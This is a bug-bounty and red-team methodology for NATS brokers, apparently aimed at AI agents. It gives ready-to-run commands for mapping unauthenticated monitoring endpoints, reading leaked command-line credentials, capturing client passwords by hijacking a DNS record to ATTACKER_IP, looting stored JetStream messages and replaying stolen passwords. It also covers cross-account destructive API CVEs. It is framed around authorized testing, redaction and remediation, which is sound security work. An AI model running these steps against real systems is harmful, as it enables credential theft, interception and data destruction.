---
technology: NATS
kind: bug-bounty-methodology
audience: ai-agent
status: upstream-only
family: messaging
version: "1.1"
source: "upstream-only; zero corpus evidence by design (owner-approved new-unit wave 2026-11-13) — verified against docs.nats.io (monitoring endpoints and query params, subjects/wildcards, JetStream direct get, authorization/encryption/decentralized-auth, TLS docs) and the nats-server repo + rewritten from HackTricks (src/network-services-pentesting/4222-pentesting-nats.md), CC BY-NC 4.0, accessed 2026-11-13"
provenance: "hybrid: corpus-grounded (1 ledger rows, internal coverage ledger) + HackTricks enrichment 2026-11-13; FastAPI-standard expansion 2026-12-02 — verified against docs.nats.io (monitoring reference incl. /connz, /jsz, /subsz, /accountz, /accstatz params; authorization deny/empty-allow semantics; JetStream Direct Get) and primary advisories (NATS 2025-01/CVE-2025-30215, 2026-12/CVE-2026-33222, 2026-14/CVE-2026-33247, 2022-04/CVE-2022-29946, 2021-01/CVE-2021-3127); credit in source line"
last-refresh: 2026-12-02
---

# NATS bug-bounty methodology

Companion overview: [[nats]].

Scope: the NATS client port 4222, the optional HTTP monitoring port 8222, JetStream persistence, account/subject authorization boundaries, and the credential-capture chain against DNS-dependent plaintext clients. Sibling brokers with their own units: [[activemq]], [[rabbitmq]], [[mqtt]].

**Audience and discipline:** red teamers and bug hunters under written authorization. Every technique here is single-connection, low-volume, and evidence-oriented. NATS was built for trusted internal networks, so most of its disclosure happens *before* you send a byte and *without* touching message flow — lean into that. Do not flood 4222 with connect attempts, do not create JetStream consumers that advance ack cursors on live work queues, and do not purge/move/restore streams except as an explicitly authorized, gated proof (those APIs destroy or relocate data — see Phase 4).

## Where the money is (triage priority)

Read the Phase 0 banner, then work this table top-down. The payouts cluster at the top two rows; everything below is reachable once you hold any credential or any socket.

| Priority | Class | Typical NATS shape | Typical severity |
|---|---|---|---|
| 1 | Plaintext credential capture | `auth_required:true` + `tls_required:false` → client sends `CONNECT {"user","pass"}` in clear; harvest via DNS-name hijack or on-path (Phase 3) | Critical |
| 2 | Unauthenticated broker | `auth_required:false` on 4222 → wildcard subscribe `>`, publish anywhere, JetStream looting with no credential | High–Critical |
| 3 | Monitoring-port exposure | 8222 unauthenticated → `/connz` `/jsz` `/accountz` map users, subjects, streams, accounts; **`/debug/vars` leaks argv-supplied credentials** (CVE-2026-33247) | Medium–High |
| 4 | JetStream history looting | any credential → `stream get` / Direct Get reads stored payloads (secrets, PII, auth events) without creating a consumer (Phase 4) | High–Critical |
| 5 | Account-isolation / JetStream API authz bypass | cross-account purge, server-remove, stream-move, stream-restore (CVE-2025-30215, CVE-2026-33222) | High–Critical |
| 6 | Subject-permission bypass / misconfig | deny evaded via wildcard queue subscribe (CVE-2022-29946, < 2.8.2); `publish: []` parses as *no restriction*; import-token binding not enforced (CVE-2021-3127) | Medium–High |
| 7 | Weak / shared auth material | server-wide `token`, reused NKey seed, weak password, bcrypt-in-config that still ships plaintext on the wire | Medium–High |
| 8 | Plaintext on the wire | no `tls_required` → every `PUB`/`SUB` payload readable by anyone on-path (a deployment-boundary finding no scanner asserts for you) | Medium (hardening) |

Phase 0 fingerprints; Phase 1 harvests the monitoring port for free; Phases 2–4 are where credentials, live traffic, and stored history pay out; Phase 4½ tests the account boundary; Phase 5 writes the fix.

## Phase 0 — Banner triage (pre-auth)

**Precondition:** TCP reach to 4222 (or whatever port the `INFO` banner is served on). No credential needed — the server speaks first.

The server speaks first; `nc` is a complete NATS client for recon:

```bash
echo | nc 198.51.100.10 4222
# INFO {"server_id":"NCLWJ...","version":"2.11.3","proto":1,
#       "auth_required":true,"jetstream":true,"max_payload":1048576}
# -ERR 'Authorization Violation'
```

```bash
nmap -p4222 -sV --script banner 198.51.100.10
```

Decision table on the INFO fields: `auth_required:false` → Phase 2 unauthenticated; `auth_required:true` + `tls_required:false` → Phase 3 credential capture is viable; `jetstream:true` → Phase 4 looting after any cred; `tls_required:true` → capture requires TLS without server-identity validation (rare, weaker).

Deeper interaction: the official `nats` CLI (`go install github.com/nats-io/natscli/nats@latest`); check the Go toolchain requirement before building. Failed auth raises `nats: Authorization Violation` immediately — no meaningful RPC without valid creds.

**Fields worth reading beyond the four above:** `tls_available`/`tls_required` (is the handshake upgradable, is it mandatory), `tls_verify` (does the server demand a client cert — if true, name-hijack capture in Phase 3 is defeated), `cluster`/`connect_urls` (sibling nodes to sweep in Phase 1), `max_payload` (upper bound on a single message — looting-size ceiling), `headers` (header-message support), `nonce` (present ⇒ NKey/JWT auth, so passwords may not be the credential in play), and `proto`/`git_commit` (exact build for CVE matching against the Phase 7 table). A fresh `nats-server` with no config file admits every connection and runs no TLS — so `auth_required:false` is the out-of-the-box default, not necessarily a deliberate choice.

**Evidence to capture:** the full `INFO` JSON verbatim (it is your version + posture fingerprint and the diff baseline), the `-ERR` line on a bad `CONNECT`, and the `nmap -sV` line. One connection is enough; do not loop.

## Phase 1 — Monitoring port (8222, unauthenticated by default)

**Precondition:** HTTP reach to the monitoring port. It is **off until an operator enables it** (`http_port: 8222` in config, or `-m 8222` on the command line; `8222` is conventional, not fixed), it serves **plain HTTP**, and **it is unauthenticated by default** — anyone who can reach it reads everything below. In a cluster each node reports only the connections and assets *it* sees, so sweep every member (`connect_urls`/`/routez` give you the list).

Before guessing subjects, ask the node what it already knows. Each endpoint is a plain GET returning JSON; query params scope it:

```bash
curl -s 'http://198.51.100.10:8222/connz?subs=true&auth=true' \
  | jq -r '.connections[] | [.account, .authorized_user, (.subscriptions_list // [] | join(","))] | @tsv'
curl -s 'http://198.51.100.10:8222/jsz?accounts=true&streams=true' | jq
curl -s 'http://198.51.100.10:8222/varz' | jq '{version, connections, in_msgs}'
curl -s 'http://198.51.100.10:8222/routez' | jq
```

`?subs=true` lists each connection's subscriptions (subject names), `?auth=true` fills in account and authorized user, `?acc=<name>` scopes to one account. A node reports only the connections IT sees — sweep every cluster member. Output feeds Phase 2/4: subject names and JetStream stream names.

**The full endpoint map (all unauthenticated when the port is open).** The reference index lists, beyond the four above: `/subsz` (subscription routing — subjects and queue groups), `/accountz` (account **names** + import/export config), `/accstatz` (per-account message/byte/connection stats), `/gatewayz` and `/leafz` (supercluster gateways and leaf nodes — more sockets to sweep), `/healthz` (OK/error liveness), `/statsz`, `/ipqueuesz`, `/idz`, `/raftz`, `/profilez`, and the Go-expvar endpoint `/debug/vars`. Three of these turn recon into a near-complete map with no credential:

```bash
# Account names before you hold any credential — the account axis of the whole deployment
curl -s 'http://198.51.100.10:8222/accountz' | jq '{system_account, accounts}'
# Which subscriptions would catch a message sent to a subject you care about (literal subject)
curl -s 'http://198.51.100.10:8222/subsz?subs=true&test=orders.payment' | jq '.subscriptions_list'
# JetStream, full walk: every account, stream, and consumer the node holds
curl -s 'http://198.51.100.10:8222/jsz?accounts=true&streams=true&consumers=true' \
  | jq -r '.account_details[]?.stream_detail[]? | [.name, (.state.messages|tostring)] | @tsv'
```

Two parameter-spelling notes from the docs: the human overview uses the shorthand `?subs=true` and `?acc=NAME`, while the JSON reference schema names the fields `?subscriptions=true` and `?account=NAME` (and `consumer`, singular, on `/jsz`). If the short form returns nothing, retry with the long form — both are documented on the same server line, so test against the live node rather than trusting one spelling.

**`/debug/vars` — credentials in the clear (CVE-2026-33247, current).** NATS exposes Go's `expvar` at `/debug/vars`, which includes the server's command line. If an operator passed a static credential as a command-line argument (`nats-server --user admin --pass s3cr3t`, or an auth token via argv), that value is visible to anyone who can read the monitoring port — a pre-auth credential capture with a single GET, no name-hijack needed. Fixed in 2.12.6 / 2.11.15 by scrubbing credentials from the exposed cmdline.

```bash
curl -s 'http://198.51.100.10:8222/debug/vars' | jq '.cmdline'
# ["nats-server","--user","admin","--pass","s3cr3t","-m","8222"]   ← harvest, then stop
```

**Evidence to capture:** the `/connz?subs=true&auth=true` TSV (user × account × subscriptions), the `/accountz` account list, the `/jsz` stream inventory, and — if present — the `/debug/vars` cmdline array. Redact captured secrets in the report to the minimum that proves the exposure. One GET per endpoint per node; do not poll.

## Phase 2 — Live traffic with any (or no) credential

**Precondition:** either `auth_required:false` (no credential), or a working credential from Phase 1/3. Core NATS has no history — you observe only what is published *while you listen* — so this phase is a live tap, not a looting step; retained history is Phase 4.

Store the working credential as a CLI context once, then subscribe wildcards:

```bash
nats context add target -s nats://198.51.100.10:4222 --user USERNAME --password '<PASSWORD>'
nats sub --context target '>'          # everything new in this account
nats sub --context target 'orders.>'   # narrow to an interesting branch
```

Wildcard semantics: `*` matches exactly one token, `>` the entire trailing hierarchy. Core NATS never replays old messages — you observe only what is published while you listen; subject permissions or a different account can block delivery even when the subscribe succeeds. Retained history is Phase 4.

**Reading the permission model from behaviour.** NATS authorization is two independent allow/deny lists per user (publish, subscribe) over subjects, and the delivery rules decide what a subscribe actually yields:

- A subscribe to `>` that returns *nothing* does not mean the account is empty — the server **accepts a wildcard subscribe that overlaps a deny and silently filters the denied subjects out at delivery time**. You see a healthy subscription and a quiet stream; the interesting subjects may simply be filtered. Narrow toward specific subjects seen in `/connz`/`/subsz` to distinguish "no traffic" from "denied."
- A denied **publish** returns an explicit error; a denied **request** just *times out* and looks identical to "no responder." Do not read a timeout as "subject does not exist."
- When a subject matches both allow and deny, **deny wins**. A permission block with neither list means **unrestricted**. Critically, an empty allow list is *not* a lockdown: `publish: []` parses as "no list at all," i.e. unrestricted publish — a config-review finding in its own right (see the config pairs below).

**Evidence to capture:** the exact subject(s) subscribed, a short redacted sample of the messages observed (subject + minimal payload proving sensitivity), and the wall-clock window you listened. Never leave a long-running subscription; capture the proof and disconnect.

## Phase 3 — Credential capture via name hijack

**Precondition:** a plaintext client path — `auth_required:true` + `tls_required:false`, OR TLS without server-identity validation. If the banner shows `tls_verify:true` or the client validates the server certificate, simple impersonation is defeated; note that and pivot to the on-path / `/debug/vars` routes instead.

For a broker reached by DNS name (typical: `nats-svc.example.com`):

1. Check for a stale record. If the name returns NXDOMAIN, default AD dynamic-update ACLs often let a low-privileged domain user recreate it (background: [[dns]]).
2. Point it at you:

```bash
nsupdate
> server 198.51.100.5
> update add nats-svc.example.com 60 A ATTACKER_IP
> send
```

3. Mirror the real banner and listen — nothing past the INFO frame is needed to harvest:

```bash
nc 198.51.100.10 4222 | head -1 | nc -lnvp 4222
```

The first internal client that resolves the hijacked name emits a plaintext `CONNECT` frame with the `user`/`pass` pair plus telemetry (client name, Go version, protocol level). Conditions: plaintext NATS, or TLS without server-identity validation; correctly validated TLS defeats simple DNS impersonation. For longer engagements, build `nats-server` from source for the target version — TRACE logging exposes usernames, instrumentation or packet capture can surface more auth material when the transport is unencrypted.

**What actually crosses the wire, by auth method** (so you know what a captured frame yields): `user`/`password` and server-wide `token` auth send the secret **in clear** inside `CONNECT` — these are the full harvest. **bcrypt-hashed** passwords in the server config protect the file at rest only; the client still sends the plaintext, so capture is unaffected. **NKey** and **decentralized JWT/operator** auth sign a server-issued `nonce`, so the seed/private key never crosses the wire — a capture yields the signed nonce and the (public) user JWT, not a replayable secret; downgrade your expectation to "identity + JWT disclosure," not "password." **mTLS client certs** cannot be harvested by a plaintext impersonator at all. Read the banner's `nonce`/`tls_verify` fields before you assume a password is in play.

**The passive, no-hijack alternative.** On-path observation (an authorized SPAN/tap, or the `/debug/vars` argv leak from Phase 1) harvests the same `user`/`pass` without touching DNS — prefer it when you have the vantage, because it is lower-impact and does not risk disrupting the real client's name resolution.

**Evidence to capture:** the captured `CONNECT` frame (redact the password to a prefix in the report), the timestamp, and the exact precondition that made it possible (`tls_required:false` from the Phase 0 banner). State explicitly that the DNS change is reversible and remove your record when done — a name hijack is a state-changing action; gate it on written authorization.

## Phase 4 — JetStream looting

**Precondition:** `jetstream:true` in the banner and any accepted credential (or an unauthenticated broker). This phase reads **stored history**, which is where secrets persist long after the live tap in Phase 2 goes quiet.

With any accepted credential:

```bash
nats account info --context target    # quotas, stream count, expiration
nats stream list --context target     # names + message totals
nats stream info auth_logs --context target
nats stream view auth_logs --context target
```

**Read stored messages without a consumer** — `stream get` fetches by sequence or last-per-subject without creating a consumer or advancing any ack cursor (useful when consumer creation is denied or would disturb a work queue; the account still needs publish rights on the get-request subject plus a reply-inbox subscribe):

```bash
nats stream info auth_logs --context target          # note sequences + subjects
nats stream get auth_logs 1 --context target
nats stream get auth_logs --last-for logs.auth --context target
```

For a narrow account that can hit the get subject but not list streams, speak the API directly — response JSON carries base64-encoded message data:

```bash
nats request --context target '$JS.API.STREAM.MSG.GET.auth_logs' '{"last_by_subj":"logs.auth"}'
```

Loot pattern: telemetry pipelines persist raw JSON auth events onto subjects like `logs.auth`; payloads have included live AD usernames and passwords, replayable against Kerberos-aware services with a tool such as netexec (`netexec smb DC -u USER -p PASS -k`).

**Direct Get — the quieter read path.** When a stream has `allow_direct` enabled (the `nats` CLI turns it on for streams it creates; `nats stream info` shows `Direct Get: true`), a second, lighter read API exists on `$JS.API.DIRECT.GET.<stream>`. It is answered by **any server holding a replica of the stream — not only the leader — and by `mirror_direct` mirrors**, so it can succeed from a node where the normal leader-only `STREAM.MSG.GET` is blocked or slow, and it still **never advances a consumer and never acks**. It is *not* read-after-write coherent (you may miss the very latest write), which does not matter for looting history. Request bodies accept `{"seq":N}`, `{"last_by_subj":"..."}`, `{"next_by_subj":"..."}`, and batched forms (`batch`, `max_bytes`, `multi_last`):

```bash
# requires allow_direct on the stream; reads without touching any consumer cursor
nats request --context target '$JS.API.DIRECT.GET.auth_logs' '{"last_by_subj":"logs.auth"}'
nats request --context target '$JS.API.DIRECT.GET.auth_logs' '{"seq":1}'
```

**Filesystem angle:** any file-read primitive (exposed NFS export, arbitrary-read bug, container mount) reaches the JetStream store directory — stream state and message payloads are recoverable from the raw store files, a way to loot history without touching 4222 at all.

**Evidence to capture:** the stream name + sequence/subject you read, one redacted decoded payload proving sensitivity, and which read path you used (`stream get`, Direct Get, API, or filesystem). Reading is non-destructive — but do **not** create durable consumers on live streams, and never issue purge/move/restore here (that is Phase 4½, gated).

## Phase 4½ — Account-isolation and JetStream-API authorization boundaries

**Precondition:** a credential with *some* JetStream management rights in *one* account, on a server you can version-fingerprint (Phase 0 `version`/`git_commit`). The claim you are trying to prove: **one account's management permission reaches another account's assets, or a narrowly-scoped permission reaches beyond its scope.** This is the account-isolation guarantee NATS promises, and two current advisories show where it broke.

- **Cross-account JetStream admin APIs (CVE-2025-30215, NATS 2025-01, CVSS 9.6, fixed 2.11.1 / 2.10.27).** Four admin APIs shipped with **no authorization check**: `$JS.API.ACCOUNT.PURGE.*` (destroys an account's JetStream config and data), `$JS.API.SERVER.REMOVE`, `$JS.API.ACCOUNT.STREAM.MOVE.*.*`, and `$JS.API.ACCOUNT.STREAM.CANCEL_MOVE.*.*`. Any user that can publish on `$JS.>` (or specifically `$JS.API.ACCOUNT.>` / `$JS.API.SERVER.>`) — which a single-account admin with `>` or `$JS.>` typically holds — could invoke them against **any other account**, crossing the isolation boundary. These are destructive/relocating, **not** disclosure (the advisory notes none of the four expose stream contents). On an affected version, the *finding* is the missing check; **proving it requires a destructive call, so do it only on an authorized, disposable asset you control, with the change gated and recorded** — or report the version gate plus the permission precondition without firing it.
- **Stream-restore endpoint authz bypass (CVE-2026-33222, NATS 2026-12, CVSS 4.9, fixed 2.11.15 / 2.12.6).** A user with JetStream admin access to restore *one* stream could **restore to other stream names**, overwriting data they should not reach (integrity impact; high privilege required). Workaround upstream: temporarily remove limited JetStream-restore permissions. Same gating caution — restore overwrites.
- **Subject-permission deny bypass (CVE-2022-29946, fixed 2.8.2).** On servers before 2.8.2, a user whose ACL had a **positive wildcard subscribe** plus a **deny** on a subject that wildcard matched could still receive the denied subject's messages **via a queue subscription on the wildcard** — the deny filter was not applied on that receive path. If you hold such an ACL and the version is in range, a wildcard queue subscribe is the probe.
- **Import-token binding (CVE-2021-3127, fixed nats-server 2.2.0 / jwt 2.0.1).** Historical context only: import tokens were not bound to the importing account, so an account could reuse another's token to reach subjects beyond the one named. One-line relevance today: on long-unpatched operator-JWT deployments, audit account JWTs for cross-account import reuse.

**Evidence to capture:** the exact server `version`/`git_commit` from Phase 0, the subject/API you invoked, your account and its permission set (showing the privilege you held was *below* what the action required), and — for the destructive APIs — the authorization reference and the disposable target you confined the proof to. Version + permission precondition is often a complete, responsible report *without* firing a destructive call.

## VULNERABLE / SECURE — server configuration

NATS has no application code to audit; its failure modes live in the server config file. When source/config is in scope, these are the pairs to grep for.

```hcl
# VULNERABLE — open broker, public monitoring, plaintext on the wire
port: 4222
http_port: 8222            # monitoring: unauthenticated AND bound to every interface
# (no authorization{} block) → every connection admitted, wildcard pub/sub for all
# (no tls{} block)           → CONNECT credentials and all payloads cross the wire in clear
jetstream {}

# SECURE — TLS mandatory, monitoring loopback-only, scoped users
tls {
  cert_file: "/etc/nats/server-cert.pem"
  key_file:  "/etc/nats/server-key.pem"
  verify:    true          # demand client certs (mTLS) → defeats name-hijack capture
}
http: "localhost:8222"     # monitoring bound to loopback; front it with a proxy doing mTLS/authz
authorization {
  users = [
    { user: "order-svc", password: "$2a$11$...bcrypt...",
      permissions: {
        publish:   { allow: ["orders.>"] }
        subscribe: { allow: ["orders.>", "_INBOX.>"] }
      } }
  ]
}
```

```hcl
# VULNERABLE — an empty allow list is NOT a lockdown
permissions { publish: [] }        # parses as "no list" → UNRESTRICTED publish

# VULNERABLE — relying on deny to carve exceptions (CVE-2022-29946 shape on < 2.8.2,
#              and fragile in general: a wildcard queue-sub receive path can skip the deny)
permissions { subscribe: { allow: ["events.>"], deny: ["events.secret"] } }

# SECURE — grant only, never deny; narrow the allow list instead of denying inside a wildcard
permissions { subscribe: { allow: ["events.public.>"] } }
```

Config-review checklist: no `authorization`/`accounts` block at all (open broker); `http_port`/`-m` bound to a routable interface; `token:` as a single server-wide shared secret; credentials passed on the command line (CVE-2026-33247 argv leak) instead of a config file or env; `tls{}` absent or `verify:false` on the client port; empty-allow permission blocks; deny-based exception carving; and a `version` below the Phase 7 fixed lines.

## Noise and scope discipline (what NOT to do at volume)

- **One connection per probe.** 4222 accepts a flood of `CONNECT` attempts cheaply; a credential-stuffing or connect storm is both out of most ROE and trivially logged. Phase 0 needs exactly one connection.
- **Do not create durable JetStream consumers on live streams.** A consumer advances ack cursors and can starve or double-deliver a production work queue. Use `stream get` / Direct Get, which touch no cursor.
- **Never purge / move / cancel-move / restore except as a gated, authorized proof on a disposable asset.** The Phase 4½ APIs destroy or relocate data. A version gate plus the permission precondition is usually a complete report without firing them.
- **A DNS name hijack is state-changing and affects real clients' resolution.** Gate it, keep the TTL short, and remove the record immediately after capture.
- **Monitoring endpoints: GET once per node, do not poll.** The data is static-ish; a scraping loop adds noise without new signal.
- **Redact harvested secrets** in evidence to the minimum that proves the exposure, and clean up any context/record you created.

## Phase 5 — Reporting the fix

Enforce and validate TLS (`tls_required` behavior), consider mTLS client certs (NKeys/`.creds` are auth material, distinct from TLS client certificates); delegate DNS update rights for broker names and audit dynamic changes; scrub secrets before publishing, set retention/age limits, restrict stream-management permissions; alert on banner anomalies (short-lived connections, INFO that deviates from the deployed template — spoofed servers).

**Structure every finding impact-first**, with the single-request PoC, the exact precondition from the banner, and a config-level remediation the triager can paste:

- **Credential capture (Phase 3):** title it "plaintext NATS credentials harvestable by DNS impersonation / on-path on `nats://host:4222`"; precondition `tls_required:false`; fix is a mandatory `tls{}` block with `verify:true`. Severity Critical.
- **Monitoring exposure (Phase 1):** "unauthenticated NATS monitoring on `:8222` discloses users, subjects, streams, accounts" — upgrade to Critical if `/debug/vars` leaks argv credentials (patch to 2.12.6 / 2.11.15 *and* move creds off the command line). Fix: bind to loopback / front with an authenticating proxy.
- **JetStream looting (Phase 4):** "stored secrets readable with low-privilege credential" — fix is narrowed stream-management permissions, retention/age limits, and secret-scrubbing upstream of publish.
- **Account-isolation bypass (Phase 4½):** cite the CVE and the version gate; fix is the upstream patch, with the permission-restriction workaround as interim.
- **Plaintext on the wire (priority 8):** often a hardening note in a bounty, but in an authorized assessment it is frequently the single most important observation — frame it as a deployment requirement (TLS on the segment), not an application bug.

Map severities to the program rubric; most NATS findings are access-control (CWE-285/287) and information-disclosure.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. A claim you attacked and could not break is evidence; a ticked checklist is not. For each, record the method, the payload, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The broker admits unauthenticated clients | `INFO.auth_required:true` and a bare `CONNECT` returns `-ERR 'Authorization Violation'` (Phase 0) |
| Credentials cross the wire in clear and are harvestable | `tls_required:true` with `tls_verify:true`, or clients validate the server cert — impersonation yields nothing replayable (Phase 3) |
| The monitoring port hands over a free map | `:8222` is unreachable / loopback-only / auth-gated, and `/debug/vars` carries no argv credential (Phase 1) |
| A held credential reads stored JetStream history | `stream get` / Direct Get / the raw API are all denied for your account, and the store directory is unreachable (Phase 4) |
| One account's management permission reaches another's assets | the server is ≥ 2.11.1/2.10.27 (and ≥ 2.11.15/2.12.6 for restore), and cross-account API calls are refused (Phase 4½) |
| A deny-listed subject is still deliverable | no wildcard-queue-subscribe receive path leaks the denied subject (CVE-2022-29946 is patched, ≥ 2.8.2) |
| Message payloads are readable by an on-path observer | traffic is TLS-protected on every segment you can observe (priority 8) |

The one claim you can rarely close from outside: **plaintext-on-the-wire when TLS terminates at a sidecar/ingress in front of NATS.** Name it as a deployment requirement on the operator, not a property proven absent.

## Appendix — tools in prose

`nats` (natscli: contexts, sub, stream view/get, request, account info), `nc`, `nmap` (banner NSE), `curl` + `jq` for the monitoring endpoints, `nsupdate` for DNS hijack, netexec for cred replay, `nats-server` source for lab-side banner mirroring and TRACE analysis.

## Known CVE quick table (verified)

Weighted to current-year advisories; older entries are one-line context. Fingerprint the build in Phase 0, then gate each check on the `version`.

| Component | CVE / advisory | Problem (attacker view) | Fixed |
|---|---|---|---|
| nats-server (JetStream) | **CVE-2025-30215** / NATS 2025-01 (CVSS 9.6) | Four admin APIs (`ACCOUNT.PURGE`, `SERVER.REMOVE`, stream `MOVE`/`CANCEL_MOVE`) lacked authz — a user with `$JS.>` publish in one account could destroy/relocate JetStream assets in **any** account, breaking account isolation (no content disclosure) | 2.11.1 / 2.10.27 |
| nats-server (JetStream) | **CVE-2026-33222** / NATS 2026-12 (CVSS 4.9) | Stream-restore authz bypass — a user able to restore one stream could **restore to other stream names**, overwriting protected data (integrity; high privilege) | 2.11.15 / 2.12.6 |
| nats-server (monitoring) | **CVE-2026-33247** / NATS 2026-14 | Credentials passed via command-line **argv** are exposed through the monitoring port's `/debug/vars` cmdline — pre-auth credential read with a single GET | 2.12.6 / 2.11.15 |
| nats-server (authz) | CVE-2022-29946 / NATS 2022-04 | Positive wildcard subscribe + deny on a matched subject → a **queue** subscriber on the wildcard still received the denied subject's messages | 2.8.2 |
| nats-server / jwt | CVE-2021-3127 / NATS 2021-01 | Import tokens not bound to the importing account → reuse another account's token to reach subjects beyond the one named (operator-JWT deployments) | nats-server 2.2.0 / jwt 2.0.1 |

Audit the **deployed** binary, not a repo tag — container images pin stale server versions long after a changelog looks clean. CVE-2025-30215 and the two 2026 rows all cluster around the monitoring/JetStream surface this methodology spends most of its time in.

## References

- NATS docs — Monitoring endpoints (overview): https://docs.nats.io/running-a-nats-service/nats_admin/monitoring
- NATS docs — System monitoring reference (`/varz`, `/connz`, `/subsz`, `/jsz`, `/accountz`, `/accstatz` schemas and params): https://docs.nats.io/reference/system/monitor
- NATS docs — Authorization (allow/deny, deny-wins, empty-allow semantics, queue permissions): https://docs.nats.io/learn/security/authorization
- NATS docs — Authentication basics (user/password, token, NKey nonce, bcrypt-at-rest, mTLS): https://docs.nats.io/running-a-nats-service/configuration/securing_nats/auth_intro
- NATS docs — Encryption & TLS (plaintext-on-the-wire, `verify_and_map`): https://docs.nats.io/learn/security/encryption
- NATS docs — Decentralized (operator/JWT) auth: https://docs.nats.io/learn/security/decentralized-auth
- NATS docs — JetStream Direct Get (`allow_direct`, replica/mirror answering, non-coherent read, no ack): https://docs.nats.io/learn/jetstream/get-direct
- NATS docs — Reading back messages (stream get vs direct get): https://docs.nats.io/learn/jetstream/reading-back
- CVE-2025-30215 — GHSA-fhg8-qxh5-7q3w: https://github.com/nats-io/nats-server/security/advisories/GHSA-fhg8-qxh5-7q3w ; canonical advisory: https://advisories.nats.io/CVE/secnote-2025-01.txt
- CVE-2026-33222 — GHSA-9983-vrx2-fg9c: https://github.com/nats-io/nats-server/security/advisories/GHSA-9983-vrx2-fg9c ; Go report GO-2026-4832: https://pkg.go.dev/vuln/GO-2026-4832 ; canonical: https://advisories.nats.io/CVE/secnote-2026-12.txt
- CVE-2026-33247 — GHSA-x6g4-f6q3-fqvv, credentials via argv exposed through `/debug/vars`; canonical advisory: https://advisories.nats.io/CVE/secnote-2026-14.txt
- CVE-2022-29946 — canonical advisory: https://advisories.nats.io/CVE/CVE-2022-29946.txt
- CVE-2021-3127 — canonical advisory: https://advisories.nats.io/CVE/CVE-2021-3127.txt
- HackTricks — 4222 pentesting NATS (CC BY-NC 4.0), source material rewritten for Phases 0/3: src/network-services-pentesting/4222-pentesting-nats.md
